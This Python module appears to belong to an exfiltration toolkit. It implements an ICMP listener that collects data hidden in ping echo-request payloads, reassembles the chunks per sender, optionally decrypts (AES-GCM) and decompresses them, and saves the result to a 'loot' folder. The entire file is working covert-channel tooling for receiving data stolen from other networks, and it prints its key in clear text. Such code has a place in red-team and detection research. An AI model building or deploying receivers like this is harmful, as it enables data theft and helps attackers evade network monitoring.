# protocols/icmp.py
import os
import socket
import struct
import zlib
import secrets
from datetime import datetime
from pathlib import Path

from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.exceptions import InvalidTag

from .protocol_handler import ProtocolHandler
from .utils import derive_key

class ICMPHandler(ProtocolHandler):
    NAME = 'icmp'

    def __init__(self, config: dict):
        super().__init__(config)
        # Listen IP for ICMP (0.0.0.0 = all interfaces)
        self.ip         = config.get('ip', '0.0.0.0')
        self.decrypt    = config.get('decrypt', False)
        self.decompress = config.get('decompress', False)
        self.debug      = config.get('debug', False)
        self.key_str    = config.get('key', '')
        if self.decrypt and not self.key_str:
            raise ValueError("icmp.decrypt requires icmp.key")
        self.key = derive_key(self.key_str) if self.decrypt else None
        # sessions keyed by (ip, ident)
        self.sessions = {}

    def start(self):
        # raw ICMP socket
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        sock.bind((self.ip, 0))
        print(f"[*] ICMP listening on {self.ip}")
        print(f"[*] ICMP handler started (decrypt={self.decrypt}, decompress={self.decompress})")
        if self.decrypt and self.key_str:
            print(f"[*] Using AES key for ICMP: {self.key_str}")

        while True:
            packet, addr = sock.recvfrom(65535)
            ip = addr[0]
            if self.debug:
                print(f"[DEBUG] Received raw packet from {ip}, size={len(packet)} bytes")
            # ensure enough for IPv4 + ICMP header
            if len(packet) < 28:
                continue
            ihl = packet[0] & 0x0F
            ip_header_len = ihl * 4
            if len(packet) < ip_header_len + 8:
                continue

            # parse ICMP header
            icmp_start = ip_header_len
            icmp_header = packet[icmp_start:icmp_start+8]
            icmp_type, code, chksum, ident, seq = struct.unpack('!BBHHH', icmp_header)
            if self.debug:
                print(f"[DEBUG] ICMP type={icmp_type}, ident={ident}, seq={seq}")
            # only echo-request
            if icmp_type != 8:
                continue
            payload = packet[icmp_start+8:]

            session_key = (ip, ident)

            # header packet
            if seq == 0:
                if len(payload) < 4:
                    continue
                length = struct.unpack('!I', payload[:4])[0]
                sid = secrets.token_hex(4)
                self.sessions[session_key] = {'id': sid, 'length': length, 'chunks': {}}
                print(f"[+] ICMP upload start from {ip}, {length} bytes (session {sid})")
                continue

            # skip if no session
            if session_key not in self.sessions:
                if self.debug:
                    print(f"[DEBUG] No active session for key {session_key}, skipping")
                continue

            session = self.sessions[session_key]
            # store chunk
            session['chunks'][seq] = payload[:4]
            expected = (session['length'] + 3) // 4
            if self.debug:
                print(f"[DEBUG] Stored chunk {seq}/{expected} for session {session['id']}")
            if len(session['chunks']) < expected:
                continue

            # assemble data
            raw = b''.join(session['chunks'][i] for i in range(1, expected+1))[:session['length']]

            # decrypt
            if self.decrypt:
                try:
                    raw = AESGCM(self.key).decrypt(raw[:12], raw[12:], None)
                    if self.debug:
                        print(f"[DEBUG] Decrypted payload length={len(raw)}")
                except (InvalidTag, ValueError) as e:
                    print(f"[-] ICMP decrypt failed for session {session['id']}: {e}")
                    del self.sessions[session_key]
                    continue

            # decompress
            if self.decompress:
                try:
                    raw = zlib.decompress(raw)
                    if self.debug:
                        print(f"[DEBUG] Decompressed payload length={len(raw)}")
                except Exception as e:
                    print(f"[-] ICMP decompress failed: {e}")

            # write to file
            outdir = 'loot'
            Path(outdir).mkdir(exist_ok=True)
            ts = datetime.now().strftime('%Y%m%d%H%M%S')
            fname = os.path.join(outdir, f"icmp.{session['id']}.{ts}.bin")
            Path(fname).write_bytes(raw)
            print(f"[+] Wrote {fname}")
            # cleanup
            del self.sessions[session_key]